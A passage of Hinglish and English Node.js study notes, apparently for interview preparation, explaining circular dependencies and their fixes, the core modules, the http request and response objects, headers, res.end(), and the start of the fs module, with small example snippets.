console.log('b: end');
// main.js
require('./a');



Output:

a: start
b: start
b: a.done = false     ← b ko a ka ADHA export mila
b: end
a: b.done = true
a: end
Step by step:

1. main → require('a')  → a cache mein daala {}, a chalna shuru
2. a: exports.done = false        → a ka export: { done: false }
3. a: require('b')      → a RUKA ⏸️, b cache mein, b chalna shuru
4. b: require('a')      → a cache mein mila → { done: false } de diya
                          (a ki baaki lines abhi chali hi nahi!)
5. b poora chala        → { done: true }
6. Wapas a mein         → a ki baaki lines chali → { done: true }




Asli bug: jab yeh tootta hai 💥

Real projects mein log module.exports = { ... } file ke end mein likhte hain. Tab yeh hota hai:




Asli bug: jab yeh tootta hai 💥

Real projects mein log module.exports = { ... } file ke end mein likhte hain. Tab yeh hota hai:

// user.js
const order = require('./order');

function getUser(id) { return { id, name: 'Vinay' }; }
function getUserOrders(id) { return order.getOrdersFor(id); }

module.exports = { getUser, getUserOrders };     // ← END mein export
// order.js
const user = require('./user');                  // ← user abhi adha bana hai

function getOrdersFor(id) { return [{ orderId: 1, userId: id }]; }
function getOrderWithUser(orderId) {
  const u = user.getUser(1);                     // 💥 yahan crash
  return { orderId, user: u };
}

module.exports = { getOrdersFor, getOrderWithUser };
// app.js
require('./user');
const order = require('./order');
order.getOrderWithUser(1);
// ❌ TypeError: user.getUser is not a function

Kyun: jab order.js ne require('./user') kiya, tab user.js ki last line (module.exports = {...}) abhi chali hi nahi thi. To order.js ko khaali {} mila. Baad mein user.js ne naya object assign kiya, lekin order.js ke paas purana khaali object hi atka raha.

order.js ka 'user' ──► {}                      (purana, khaali 🗑️)
user.js ka module.exports ──► { getUser, ... }  (naya, order.js ko pata hi nahi)

Yeh bug bahut confusing hota hai: function file mein saaf dikh raha hai, phir bhi is not a function aata hai. 😵 Node warning bhi deta hai:

Warning: Accessing non-existent property 'getUser' of module exports inside circular dependency
3. ES Modules mein kya hota hai?

ESM mein live bindings hain, isliye thoda better hai, lekin problem khatam nahi hoti:

// a.mjs
import { b } from './b.mjs';
export const a = 'A';
console.log(b);

// b.mjs
import { a } from './a.mjs';
export const b = 'B';
console.log(a);   // ❌ ReferenceError: Cannot access 'a' before initialization (TDZ!)
const / let export ko jaldi access kiya → TDZ error (Q1 wala concept!). CommonJS ki tarah chupchaap undefined nahi milta, saaf error milta hai, jo better hai
function declarations hoisted hote hain, isliye woh circular mein bhi aksar chal jaate hain
Value baad mein use karo (kisi function ke andar, jo baad mein call ho), to live binding ki wajah se sahi value milegi
4. Kaise pakdein?
npx madge --circular src/

Output kuch aisa:

✖ Found 1 circular dependency!
1) user.js > order.js

ESLint rule bhi hai: import/no-cycle. Isse code review mein hi pakda ja sakta hai.

5. Fix kaise karein (best se kam-best tak)
✅ Fix 1: Common code alag file mein nikalo (BEST)

Dono ko jo chahiye, use teesri file mein daalo:

PEHLE:  user.js ⇄ order.js          🔄

BAAD:   user.js ──┐
                  ├──► userRepo.js    (getUser yahan)
        order.js ─┘                   koi chakkar nahi ✅
// userRepo.js: kisi ko require nahi karta
function getUser(id) { return { id, name: 'Vinay' }; }
module.exports = { getUser };

// order.js
const { getUser } = require('./userRepo');   // user.js ki zarurat hi nahi
✅ Fix 2: Ek layer ka rule follow karo

Aksar circular dependency kharab architecture ka sign hai. Layers ek hi direction mein jaani chahiye:

routes → controllers → services → repositories → db
   (upar wala neeche wale ko require kare, neeche wala kabhi upar ko nahi)

Agar repository ko controller chahiye, to design galat hai.

🟡 Fix 3: Lazy require (function ke andar)
// order.js
function getOrderWithUser(orderId) {
  const user = require('./user');     // ← tab load jab function CALL ho
  return { orderId, user: user.getUser(1) };
}

Jab tak function call hota hai, tab tak user.js poora load ho chuka hota hai. Kaam karta hai, lekin chakkar abhi bhi hai, sirf chhup gaya. Jaldi fix ke liye theek, permanent solution nahi.

🟡 Fix 4: exports.x = use karo, module.exports = reassign mat karo
// user.js
exports.getUser = getUser;           // ✅ usi object mein jodo, naya object nahi
exports.getUserOrders = getUserOrders;

Ab order.js ke paas wahi object hai, jo baad mein bhar jaata hai. Isliye function baad mein call karne pe mil jaata hai. Lekin top level pe turant use karoge to phir bhi undefined milega.

✅ Fix 5: Dependency injection / events
// order.js: user module ko khud require mat karo, bahar se lo
module.exports = function createOrderService({ getUser }) {
  return {
    getOrderWithUser: (orderId) => ({ orderId, user: getUser(1) }),
  };
};

Ya EventEmitter se baat karo, taaki modules ek doosre ko seedha na jaanein.




A circular dependency is when modules require each other, directly like A requires B and B requires A, or through a longer chain. Node doesn't loop forever because it caches a module before executing it, so when B requires A while A is still loading, B gets A's exports as they are at that moment: a partially filled object. That causes confusing bugs. For example, if A assigns module.exports = {...} at the end, B holds the old empty object and gets 'is not a function' errors. In ES Modules, accessing a let or const export too early throws a TDZ ReferenceError instead. I detect cycles with tools like madge or ESLint's import/no-cycle. The best fix is architectural: move the shared code into a separate module and keep dependencies flowing in one direction, like routes to controllers to services to repositories. Lazy require inside a function or dependency injection can also break the cycle."



Pehle 2 basic rules yaad karo

Rule 1: JS file upar se neeche, ek ek line chalti hai.

Rule 2: require() synchronous hai. Jab ek file mein require('./x') aata hai, to woh file wahin ruk jaati hai ⏸️, pehle x.js poori chalti hai, aur phir wapas aake agli line chalti hai.

console.log('1');
require('./x');       // ⏸️ yahan ruko → x.js poori chalao → phir wapas
console.log('2');     // x.js khatam hone ke BAAD chalegi



Pehle 2 basic rules yaad karo

Rule 1: JS file upar se neeche, ek ek line chalti hai.

Rule 2: require() synchronous hai. Jab ek file mein require('./x') aata hai, to woh file wahin ruk jaati hai ⏸️, pehle x.js poori chalti hai, aur phir wapas aake agli line chalti hai.

console.log('1');
require('./x');       // ⏸️ yahan ruko → x.js poori chalao → phir wapas
console.log('2');     // x.js khatam hone ke BAAD chalegi
Ab code ko line numbers ke saath dekho
// user.js
/* 1 */ const order = require('./order');
/* 2 */
/* 3 */ function getUser(id) { return { id, name: 'Vinay' }; }
/* 4 */ function getUserOrders(id) { return order.getOrdersFor(id); }
/* 5 */
/* 6 */ module.exports = { getUser, getUserOrders };   // ← EXPORT yahan hota hai
// order.js
/* 1 */ const user = require('./user');
/* 2 */
/* 3 */ function getOrdersFor(id) { ... }
/* 4 */ function getOrderWithUser(orderId) { return user.getUser(1); }
/* 5 */
/* 6 */ module.exports = { getOrdersFor, getOrderWithUser };
Step by step: kya hota hai
🟢 Step 1: app.js ne require('./user') kiya

Node user.js shuru karne se pehle yeh karta hai:

module.exports = {};                  // khaali object bana
require.cache['user.js'] = module;    // cache mein daal diya (chalne se PEHLE)
user.js ka module.exports = {}      ← abhi khaali
🟡 Step 2: user.js ki line 1 chali
/* 1 */ const order = require('./order');   // ⏸️ user.js YAHIN RUK GAYA

user.js line 1 pe atak gaya. Lines 3, 4, 6 abhi chali hi nahi. Ab Node order.js chalane gaya.

user.js:  line 1 ⏸️ (ruka hua)
          line 3 ❌ (nahi chali)
          line 4 ❌ (nahi chali)
          line 6 ❌ (nahi chali) ← module.exports = {...} abhi NAHI hua

Isi halat ko "adha" kehte hain: file shuru ho gayi hai, lekin khatam nahi hui.

🔴 Step 3: order.js ki line 1 chali
/* 1 */ const user = require('./user');

Node cache check karta hai: "user.js? haan, cache mein hai!" (Step 1 mein daala tha)

Cache mein jo abhi hai, wahi de deta hai, aur woh hai khaali {}, kyunki user.js ki line 6 abhi chali hi nahi.

// order.js ke andar ab:
user = {}     // 😱 khaali

Node user.js ko dobara nahi chalata. Chalayega to user.js phir order.js maangega, phir order.js user.js... infinite loop ban jaata. Isliye jo adha hai, wahi de deta hai.

🟡 Step 4: order.js poori chal gayi
/* 6 */ module.exports = { getOrdersFor, getOrderWithUser };   ✅

order.js khatam. Ab wapas user.js mein, line 1 ke baad se.

🟢 Step 5: user.js ki baaki lines chali
/* 1 */ const order = require('./order');   // ✅ ab order poora mila
/* 6 */ module.exports = { getUser, getUserOrders };   // ✅ ab export hua

Lekin yahan naya object bana aur module.exports ko diya gaya.

💥 Step 6: Problem
order.js ka 'user' variable ──► {}                           (Step 3 wala, purana khaali)
user.js ka module.exports ────► { getUser, getUserOrders }   (Step 5 wala, naya)

order.js ke paas purana khaali object hai, kyunki usne Step 3 mein hi le liya tha. user.js ne baad mein naya object banaya, lekin order.js ko yeh pata hi nahi chala.

order.getOrderWithUser(1);
// user.getUser(1) → {}.getUser → undefined
// ❌ TypeError: user.getUser is not a function
Ek photo mein poora timeline 📸
TIME →

user.js : [cache {}]─[line 1 ⏸️ ...............................]─[line 3,4,6 ✅ naya {getUser}]
                         │                                      ▲
                         ▼                                      │
order.js:               [line 1: user = {} 😱]─[line 3,4,6 ✅]──┘

           order.js ne user ko YAHAN liya ↑
           jab user.js line 1 pe ATKA tha (adha)
Real life example 🏠

Maan lo aap ek form bhar rahe ho:

Aapne naam likhna shuru kiya, lekin beech mein dost ne phone kiya: "apna address bhejo"
Aapne adha bhara form ki photo bhej di (naam aadha, address khaali)
Phone rakh ke aapne form poora bhar diya
Lekin dost ke paas abhi bhi adhi photo hai 📸

order.js = dost. Usne user.js ki adhi photo le li, jab woh line 1 pe atka tha.

Bonus: functions to line 3-4 pe the, woh bhi kyun nahi mile?

Function declarations hoisted hote hain, matlab user.js ke andar getUser shuru se exist karta hai. Lekin order.js ko user.js ke andar jhaankne ki permission nahi hai (private scope!). Use sirf module.exports milta hai. Aur module.exports mein getUser line 6 pe daala jaata hai, jo abhi chali nahi thi.

user.js ke andar   : getUser ✅ exist karta hai (hoisted)
user.js ke bahar   : sirf module.exports dikhta hai → {} (line 6 abhi nahi chali)
Fix ka connection ab samjho

Agar user.js ka require('./order') line 6 ke baad hota:

// user.js
function getUser(id) { ... }
function getUserOrders(id) { ... }
module.exports = { getUser, getUserOrders };   // ✅ pehle export
const order = require('./order');              // phir require

To jab order.js ne require('./user') kiya, tab module.exports already bhara hota. Kaam chal jaata, lekin yeh jugaad hai. Asli fix wahi hai: shared code (getUser) ko alag file mein nikal do, taaki chakkar bane hi nahi.



✅ Solution 1 (BEST): shared code alag file mein nikalo
Socho: order.js ko user.js se kya chahiye tha? Sirf getUser. Aur user.js ko order.js se? Sirf getOrdersFor.
To yeh data wale functions alag files mein daal do, jo kisi ko require nahi karti.

PEHLE (chakkar):                 BAAD (seedhi line):

user.js ⇄ order.js               userService.js ──┐       ┌── orderService.js
                                                   ▼       ▼
                                          userRepo.js   orderRepo.js
                                          (kisi ko require nahi karti) ✅
userRepo.js: sirf user ka data, koi require nahi

// userRepo.js
function getUser(id) {
  return { id, name: 'Vinay' };
}
module.exports = { getUser };
orderRepo.js: sirf order ka data, koi require nahi

// orderRepo.js
function getOrdersFor(userId) {
  return [{ orderId: 1, userId }];
}
module.exports = { getOrdersFor };
userService.js: dono repos use karta hai

// userService.js
const { getUser } = require('./userRepo');
const { getOrdersFor } = require('./orderRepo');

function getUserWithOrders(id) {
  return { ...getUser(id), orders: getOrdersFor(id) };
}
module.exports = { getUserWithOrders };
orderService.js: yeh bhi dono repos use karta hai

// orderService.js
const { getUser } = require('./userRepo');
const { getOrdersFor } = require('./orderRepo');

function getOrderWithUser(userId) {
  return { order: getOrdersFor(userId)[0], user: getUser(userId) };
}
module.exports = { getOrderWithUser };
app.js:

const { getUserWithOrders } = require('./userService');
const { getOrderWithUser } = require('./orderService');

console.log(getUserWithOrders(1));
// { id: 1, name: 'Vinay', orders: [ { orderId: 1, userId: 1 } ] }

console.log(getOrderWithUser(1));
// { order: { orderId: 1, userId: 1 }, user: { id: 1, name: 'Vinay' } }
Kyun kaam karta hai: repos kisi ko require nahi karte. Services repos ko require karti hain, lekin ek doosre ko nahi. Arrows sirf neeche ki taraf jaate hain, to chakkar ban hi nahi sakta. ✅

Real project mein yahi layered structure hota hai:

routes/         → controllers ko require karte hain
controllers/    → services ko
services/       → repositories (models) ko
repositories/   → db ko
db/             → kisi ko nahi



Solution 2: Lazy require (function ke andar)

Jaldi fix chahiye, aur abhi refactor nahi kar sakte:

// order.js
function getOrdersFor(id) {
  return [{ orderId: 1, userId: id }];
}

function getOrderWithUser(orderId) {
  const user = require('./user');   // ✅ top pe nahi, function ke ANDAR
  return { orderId, user: user.getUser(1) };
}

module.exports = { getOrdersFor, getOrderWithUser };

Kyun kaam karta hai: require('./user') tab chalta hai jab function call hota hai. Tab tak user.js poori load ho chuki hoti hai, aur cache mein bhara hua module.exports milta hai.

order.js load hua → require('./user') abhi NAHI chala ✅
user.js poora load → module.exports = { getUser, ... } ✅
baad mein getOrderWithUser() call → require('./user') → cache se BHARA object ✅

Nuksaan: chakkar abhi bhi hai, bas chhup gaya. Koi naya developer require wapas top pe le gaya to bug laut aayega.


Solution 3: module.exports reassign mat karo, exports.x use karo
// user.js
const order = require('./order');

exports.getUser = function (id) { return { id, name: 'Vinay' }; };   // ✅ usi object mein jodo
exports.getUserOrders = function (id) { return order.getOrdersFor(id); };
// ❌ module.exports = { ... } NAHI likha
Kyun kaam karta hai: order.js ko jo khaali {} mila tha, user.js usi object mein baad mein functions jodta hai. To jab order.js baad mein user.getUser() call karta hai, tab woh mil jaata hai.

order.js ka 'user' ──┐
                     ├──► {} → baad mein bhar gaya { getUser, getUserOrders } ✅
user.js ka exports ──┘     (EK hi object, naya nahi bana)
Nuksaan: order.js agar top level pe turant user.getUser() call kare, to phir bhi undefined milega. Sirf baad mein call karne pe kaam karta hai. Fragile hai.

✅ Solution 4: Dependency injection (bahar se do)
order.js khud user.js ko require hi na kare. Jisko chahiye, woh pass kare:

// orderService.js
module.exports = function createOrderService({ getUser }) {   // factory
  return {
    getOrderWithUser(orderId) {
      return { orderId, user: getUser(1) };
    },
  };
};
// app.js: yahan sab jodte hain (composition root)
const { getUser } = require('./userRepo');
const createOrderService = require('./orderService');

const orderService = createOrderService({ getUser });   // dependency inject ki
console.log(orderService.getOrderWithUser(1));
Kyun kaam karta hai: orderService.js ka require mein user hai hi nahi, to chakkar ka sawaal hi nahi. Bonus: testing easy, kyunki fake getUser de sakte ho:

const service = createOrderService({ getUser: () => ({ id: 1, name: 'Test' }) });


"The best fix is architectural: find what each module actually needs from the other, and move that shared code into a separate lower-level module that doesn't require either of them, so dependencies only flow in one direction, like services depending on repositories but never on each other. Where that isn't possible right away, dependency injection works well: the module receives what it needs as a parameter instead of requiring it, which also makes testing easier. As short-term workarounds, you can move the require inside the function that uses it, so it runs after both modules have loaded, or add properties to exports instead of reassigning module.exports, so the other module's reference gets filled in later. But those only hide the cycle, so I'd verify the result with a tool like madge."
```
Fix: restructure code (move shared logic into a third module), or require lazily inside a function.


## http & Core Modules

### http Module
The Node.js http module is a built-in module that provides APIs for creating HTTP servers and handling HTTP requests and responses. without needing an external framework like Express.

Core modules, also called built-in modules, ship inside the Node.js binary itself, so they need no installation and load very fast: they aren't read from disk or node_modules. They give JavaScript system-level capabilities: fs and path for files, http, https, net and dns for networking, stream, buffer and zlib for data, events for EventEmitter, crypto for security, and os, child_process, cluster and worker_threads for system and parallel work. Their JavaScript layer is thin; the real work happens in C++ bindings over libuv, OpenSSL and zlib. Core modules always take priority over a package with the same name, and I use the node: prefix to make that explicit. Some newer modules, like node:test, only work with the prefix. I also check the docs' stability index to avoid deprecated or experimental APIs in production."

```js

Core modules woh modules hain jo Node.js ke andar hi bane hote hain. Inhe npm install nahi karna padta, aur yeh JavaScript ko server ki powers dete hain: files, network, OS, crypto.

const http = require("http");
const server = http.createServer((req, res) => {
  res.end("Hello from Node.js");
});
server.listen(3000);


const fs = require('node:fs');      // ✅ install nahi, seedha use
import path from 'node:path';       // ESM mein bhi

Core modules andar se kaise load hote hain?

Yeh node_modules se nahi aate. Yeh Node ke executable (node.exe) ke andar hi compiled hote hain:

node.exe
 ├── V8 engine
 ├── libuv
 ├── C++ bindings
└── lib
// lib --// /*.js (fs.js, http.js, path.js ...)  ← core modules ka JS code
                                              // exe ke andar packed + pre-compiled


Disk pe koi file dhoondhni nahi padti, isliye load bahut fast hota hai
Kai core modules Node start hote hi snapshot se pehle se taiyaar hote hain
Inka JS code thin wrapper hai. Asli kaam C++ bindings → libuv / OpenSSL / zlib karte hain
console.log(require.resolve('fs'));   // 'fs' (koi file path nahi! kyunki disk pe file hi nahi hai)
console.log(require.resolve('express')); // C:\...\node_modules\express\index.js


console.log(require.resolve('fs'));   // 'fs' (koi file path nahi! kyunki disk pe file hi nahi hai)
console.log(require.resolve('express')); // C:\...\node_modules\express\index.js

Priority: core module hamesha jeetta hai
// Agar node_modules/fs naam ka koi package bhi install ho...
require('fs');        // phir bhi CORE wala fs milega ✅
require('node:fs');   // 100% core, koi confusion nahi

Yeh security feature bhi hai: koi malicious package fs ya crypto ki "nakal" banake aapke code mein ghus nahi sakta.

node: prefix-only modules: kuch naye core modules sirf node: ke saath chalte hain:

require('node:test');     // ✅ built-in test runner
require('test');          // ❌ npm wala 'test' package dhoondhega
require('node:sqlite');   // ✅ built-in SQLite (Node 22.5+, abhi experimental)
require('node:sea');      // single executable apps


Category	Modules
📁 Files & paths	fs, fs/promises, path
🌐 Networking	http, https, http2, net, dgram (UDP), dns, tls
🌊 Data handling	stream, buffer, zlib, string_decoder
🔔 Events & async	events, timers, timers/promises, async_hooks
🔐 Security	crypto
⚙️ Process & system	os, process, child_process, cluster, worker_threads, v8
🛠️ Utilities	util, url, querystring, assert, readline, vm, perf_hooks
🧪 Tooling	test, inspector, repl, module



const fs = require('node:fs/promises');
const path = require('node:path');
const http = require('node:http');
const os = require('node:os');
const crypto = require('node:crypto');
const { EventEmitter } = require('node:events');
const { setTimeout: sleep } = require('node:timers/promises');
const { promisify } = require('node:util');
const zlib = require('node:zlib');
const gzip = promisify(zlib.gzip);

async function demo() {
  // 📁 files + paths
  const file = path.join(__dirname, 'note.txt');
  await fs.writeFile(file, 'Hello core modules!');

  // 🗜️ compression
  const zipped = await gzip(await fs.readFile(file));
  console.log('gzipped bytes:', zipped.length);

  // 🔐 crypto
  console.log('id:', crypto.randomUUID());

  // ⚙️ system
  console.log('cores:', os.cpus().length, '| platform:', os.platform());

  // 🔔 events
  const bus = new EventEmitter();
  bus.on('done', (msg) => console.log('event:', msg));
  bus.emit('done', 'file processed');

  // ⏱️ promise-based timer
  await sleep(100);

  await fs.unlink(file);
}
demo();

// 🌐 network
http.createServer((req, res) => res.end('ok')).listen(3000);


Check karna ho ki koi naam core module hai ya nahi:

const { isBuiltin } = require('node:module');
isBuiltin('fs');        // true
isBuiltin('node:test'); // true
isBuiltin('express');   // false
```

# HTTP kya hai?
HTTP is an application-layer protocol used for communication between clients and servers through a request-response model.
```js
HTTP (HyperText Transfer Protocol) client aur server ke beech baat karne ke rules hain. Client (browser, React app) request bhejta hai, aur server (Node.js) response deta hai.

HTTP stateless hai

Server pichhli request ko apne aap yaad nahi rakhta. Isliye login ke baad har request ke saath cookie ya token (JWT) bhejna padta hai.

HTTP vs HTTPS

HTTPS = HTTP + TLS encryption. HTTP mein data plain text mein jaata hai, to beech mein koi padh sakta hai. HTTPS mein data encrypted hota hai. Default ports: HTTP 80, HTTPS 443.

const http = require('http');

http.createServer((req, res) => {
  if (req.method === 'GET' && req.url === '/users') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify([{ id: 1, name: 'Raj' }]));
  }
  res.writeHead(404);
  res.end('Not found');
}).listen(3000);

Express isi http module ke upar bana hai.


"HTTP is a stateless, request-response protocol used for communication between a client and a server. A request has a method, URL, headers and an optional body. A response has a status code, headers and an optional body. Because it is stateless, we use cookies or tokens to identify the user. HTTPS is HTTP with TLS encryption."
```

# What is HTTP request Object ?
HTTP Request object is an object that contains all information sent by the client to the server, such as the HTTP method, URL, headers, and request body.
```js

Jab client request bhejta hai, Node us request ki saari jaankari ek object mein deta hai. Wahi req hai. Yeh http.IncomingMessage class ka object hai aur ek Readable Stream bhi hai.

http.createServer((req, res) => {
  // req = client ne kya bheja
  // res = aap kya wapas bhejoge
});

(req, res) => {
  console.log(req.method);
  console.log(req.url);
}


Maan lo request hai GET /users?page=2:

Property	Kya milta hai	Example
req.method	HTTP method	'GET'
req.url	Path + query string	'/users?page=2'
req.headers	Headers ka object, names lowercase mein	req.headers['content-type']
req.socket.remoteAddress	Client ka IP (proxy ke peeche proxy ka IP)	'127.0.0.1'
Query params kaise nikale
const url = new URL(req.url, 'http://localhost');
url.pathname;                  // '/users'
url.searchParams.get('page');  // '2' (hamesha string)


Body kaise padhe

Plain Node mein req.body nahi hota. Body chhote tukdon (chunks) mein aati hai, kyunki req ek stream hai:

http.createServer(async (req, res) => {
  try {
    const chunks = [];
    for await (const chunk of req) chunks.push(chunk);
    const body = JSON.parse(Buffer.concat(chunks).toString());
    res.end(`Hello ${body.name}`);
  } catch {
    res.statusCode = 400;
    res.end('Invalid JSON');
  }
}).listen(3000);

Production mein body ka size limit bhi lagao, warna koi bahut badi body bhejkar memory bhar sakta hai.


Express mein extra kya milta hai

Express isi req mein kuch properties jodta hai:

Property	Kahan se aata hai	Example
req.params	Route path	/users/:id par /users/5 → { id: '5' }
req.query	URL mein ? ke baad	?page=2 → { page: '2' }
req.body	Request body	express.json() middleware zaroori hai


app.use(express.json());   // iske bina JSON req.body nahi milegi

app.put('/users/:id', (req, res) => {
  res.json({ id: req.params.id, notify: req.query.notify, name: req.body.name });
});


"The request object represents the incoming HTTP request. In Node it is an instance of http.IncomingMessage, and it is a readable stream. It gives us the method, URL and headers. The body arrives in chunks, so we have to read the stream. Express extends this object with req.params, req.query and req.body, where req.body needs middleware like express.json()."
```

Request
├── Method   → GET, POST, PUT, PATCH, DELETE
├── URL
├── Headers  
└── Body  →   POST/PUT/PATCH


# What is HTTP response Object  ?

The response object is what your server uses to send data back to the client. In Node it is an instance of http.ServerResponse, and it is a writable stream. So req is what you read from, and res is what you write to.
```js

The response object is what your server uses to send data back to the client. In Node it is an instance of http.ServerResponse, and it is a writable stream. So req is what you read from, and res is what you write to.

A response has three parts: a status code, headers and a body.

const http = require('http');

http.createServer((req, res) => {
  res.statusCode = 200;                                // 1. status
  res.setHeader('Content-Type', 'application/json');   // 2. headers
  res.end(JSON.stringify({ message: 'Hello' }));       // 3. body + finish
}).listen(3000);

(req, res) => {
  res.statusCode = 200;
  res.end("Hello");
}


// Member	What it does
res.statusCode = 404	Sets the status code (default is 200)
res.setHeader(name, value)	Sets one header
res.writeHead(status, headers)	Sends the status and headers together
res.write(chunk)	Sends part of the body; can be called many times
res.end([data])	Finishes the response; always required
res.headersSent	true if the headers have already been sent

If you forget res.end(), the client keeps waiting until it times out.



The most common error

Cannot set headers after they are sent to the client

app.get('/users/:id', async (req, res) => {
  const user = await findUser(req.params.id);
  if (!user) {
    res.status(404).json({ error: 'Not found' });   // ❌ missing return
  }
  res.json(user);                                   // runs too: second response
});

res.json() sends the response, but it does not stop your function. The fix is to add return:

if (!user) return res.status(404).json({ error: 'Not found' });

One request can have only one final response.
```
Response
├── Status Code
├── Headers  (response extra information/metadata)
└── Body

```js
const http = require("http");

const server = http.createServer((req, res) => {

  if (req.method === "GET" && req.url === "/users") {

    res.statusCode = 200;

    res.setHeader("Content-Type", "application/json");

    res.end(JSON.stringify({
      users: ["Priti", "Vipin"]
    }));

    return;
  }

  res.statusCode = 404;
  res.end("Route not found");
});

server.listen(3000);
```

**headers**
HTTP headers are key-value pairs of metadata sent with an HTTP request or response that provide additional information about the request or response.
```js
HTTP headers

Headers are key-value pairs that carry extra information about a request or response. The body is the actual data, and the headers describe it: its format, who is sending it, how long to cache it, and so on.

Request Headers
├── Content-Type
├── Authorization
├── User-Agent
├── Accept
├── Cookie
└── Host

Response Headers
├── Content-Type
├── Content-Length
├── Set-Cookie
├── Cache-Control
└── Location

Common request headers (client → server)
Header	What it tells the server	Example
Host	Which website is wanted	example.com
Content-Type	Format of the body being sent	application/json
Accept	Format the client wants back	application/json
Authorization	Login credentials or token	Bearer <token>
Cookie	Cookies saved earlier	sessionId=abc
Common response headers (server → client)
Header	What it tells the client	Example
Content-Type	Format of the body returned	text/html
Set-Cookie	Save this cookie	sessionId=abc; HttpOnly; Secure
Cache-Control	How to cache the response	max-age=3600
Location	Where to go on a redirect	/login
Access-Control-Allow-Origin	Which site can read the response (CORS)



// Headers in Node.js
http.createServer((req, res) => {
  const token = req.headers['authorization'];          // read: use lowercase

  res.setHeader('Content-Type', 'application/json');   // set
  res.end(JSON.stringify({ hasToken: Boolean(token) }));
}).listen(3000);

// In Express:

const type = req.get('Content-Type');     // read, any letter case works
res.set('Cache-Control', 'no-store');     // set



Header names are case-insensitive. Node converts incoming names to lowercase, so req.headers['Authorization'] is undefined.
Headers go before the body. Once the body starts sending, you can't change them. That causes the "Cannot set headers after they are sent" error.
Content-Type and Accept are different. Content-Type is the format I am sending. Accept is the format I want back.


Content-Type is used on both sides. The client uses it to describe the request body, and the server uses it to describe the response body. Accept is normally sent only by the client.

"HTTP headers are key-value pairs that carry metadata about a request or response. For example, Content-Type describes the body format, Authorization carries credentials, and Cache-Control controls caching. In Node, I read them from req.headers in lowercase and set them with res.setHeader() before sending the body."



http.createServer((req, res) => {
  res.setHeader('Content-Type', 'text/plain');       // prepare a header
  res.writeHead(200, { 'Cache-Control': 'no-store' }); // finalize status + headers
  res.write('Hello ');                               // body, part 1
  res.write('World');                                // body, part 2
  res.end();                                         // finish
}).listen(3000);


The client gets both headers and the body Hello World.

The order is always setHeader → writeHead → write → end. None of the first three finishes the response, so you still need res.end().

Points interviewers check

1. setHeader after writeHead throws an error.

res.writeHead(200);
res.setHeader('X-Test', '1');   // ❌ ERR_HTTP_HEADERS_SENT

2. If both set the same header, writeHead wins.

res.setHeader('Content-Type', 'text/html');
res.writeHead(200, { 'Content-Type': 'application/json' });   // JSON is used

3. writeHead is optional. If you call write() or end() without it, Node automatically uses res.statusCode (200 by default) and the headers you set with setHeader.



res.end() kyun zaroori hai?

res.end() Node ko batata hai: "Response poora ho gaya, ab aur data nahi aayega."


end() na likhein to kya hoga?
http.createServer((req, res) => {
  res.write('Hello');
  // res.end() nahi hai ❌
}).listen(3000);
Browser ka loader ghoomta rahega, kyunki use lagta hai ki data abhi baaki hai.
“Hello” client tak pahunch sakta hai, par response adhoora rahega.
Connection khula rahega, jab tak client ya koi timeout use band na kare. Aisi bahut requests hon to server ke resources waste hote hain.
Node khud end() nahi lagata, kyunki use nahi pata ki aap baad mein aur data bhejoge ya nahi:

res.write('Loading...');
setTimeout(() => res.end('Done'), 2000);   // 2 second baad khatam


Teen important baatein

1. end() aakhri data bhi bhej sakta hai.

res.end('Hello');   // res.write('Hello') + res.end()

2. end() ke baad write() nahi kar sakte. Error aata hai: write after end.

3. end() function ko nahi rokta. Uske neeche ka code phir bhi chalega, isliye zaroorat ho to return res.end() likho.

Express mein res.json() aur res.send() andar se khud end() call karte hain, isliye wahan alag se nahi likhna padta.


"res.end() tells Node that the response is complete. Without it, the client keeps waiting until the connection times out. It can also send a final piece of data. In Express, res.json() and res.send() call it internally."



What happens, step by step
res.write('Hello');                             // 1
res.setHeader('Content-Type', 'text/plain');    // 2 ❌
res.end();                                      // 3 never runs
In HTTP, headers must go before the body. So on the first write(), Node automatically sends status 200 and the headers it has so far.
setHeader() is now too late, so it throws ERR_HTTP_HEADERS_SENT: Cannot set headers after they are sent to the client.
Nothing catches the error, so the whole Node process crashes, and every user is affected, not just this one.
The fix

Set the headers first:

http.createServer((req, res) => {
  res.setHeader('Content-Type', 'text/plain');   // headers first
  res.write('Hello');                            // then body
  res.end();                                     // then finish
}).listen(3000);

If you aren't sure whether the headers have gone, check res.headersSent. This is common in error handlers.

```






# fs  module
The fs (File System) module is a built-in Node.js module used to interact with files and directories, such as reading, writing, updating, and deleting files.

```js

fs Node ka core module hai jo files aur folders ke saath kaam karne deta hai: padhna, likhna, jodna, copy, rename, delete, folder banana, file ki info lena, aur file pe nazar rakhna.


const fs = require('node:fs');              // callback + sync APIs
const fsp = require('node:fs/promises');    // promise API (recommended)

Browser JavaScript disk ko chhoo nahi sakta (security sandbox). Node mein fs yahi power deta hai.

const fs = require("fs");

fs.writeFile("hello.txt", "Hello Node.js", (err) => {
  if (err) throw err;

  console.log("File created");
});

fs.readFile("hello.txt", "utf8", (err, data) => {
  if (err) throw err;

  console.log(data);
});



Teen styles: same kaam, teen tareeke
🅰️ Promise API (modern, ✅ recommended)
const fs = require('node:fs/promises');

async function main() {
  try {
    const data = await fs.readFile('note.txt', 'utf8');
    console.log(data);
  } catch (err) {
    console.error('Error:', err.message);
  }
}
main();
🅱️ Callback API (purana, abhi bhi common)
const fs = require('node:fs');

fs.readFile('note.txt', 'utf8', (err, data) => {   // error-first callback
  if (err) return console.error('Error:', err.message);
  console.log(data);
});
🅲 Sync API (blocking ⚠️)
const fs = require('node:fs');

try {
  const data = fs.readFileSync('note.txt', 'utf8');   // main thread YAHIN rukta hai
  console.log(data);
} catch (err) {
  console.error('Error:', err.message);
}


Thread pool connection: async fs kaam libuv thread pool (4 threads) mein jaata hai, jaisa pehle padha. Isliye bahut saare parallel file operations ek doosre ke liye wait kar sakte hain.



 Common operations (promise API)
const fs = require('node:fs/promises');
const path = require('node:path');

const file = path.join(__dirname, 'data', 'note.txt');   // ✅ hamesha path.join + __dirname
📖 Padhna
const text = await fs.readFile(file, 'utf8');   // string
const buf  = await fs.readFile(file);           // encoding nahi diya → Buffer (binary)
✍️ Likhna
await fs.writeFile(file, 'Hello');               // file nahi hai → banegi; hai → OVERWRITE ⚠️
await fs.appendFile(file, '\nNew line');         // end mein jodo
await fs.writeFile(file, 'x', { flag: 'wx' });   // sirf tab likho jab file NA ho (warna EEXIST)


📁 Folders
await fs.mkdir(path.join(__dirname, 'uploads/2026/12'), { recursive: true }); // poora path bana do
const names = await fs.readdir(__dirname);                                     // ['a.js', 'data', ...]
const entries = await fs.readdir(__dirname, { withFileTypes: true });
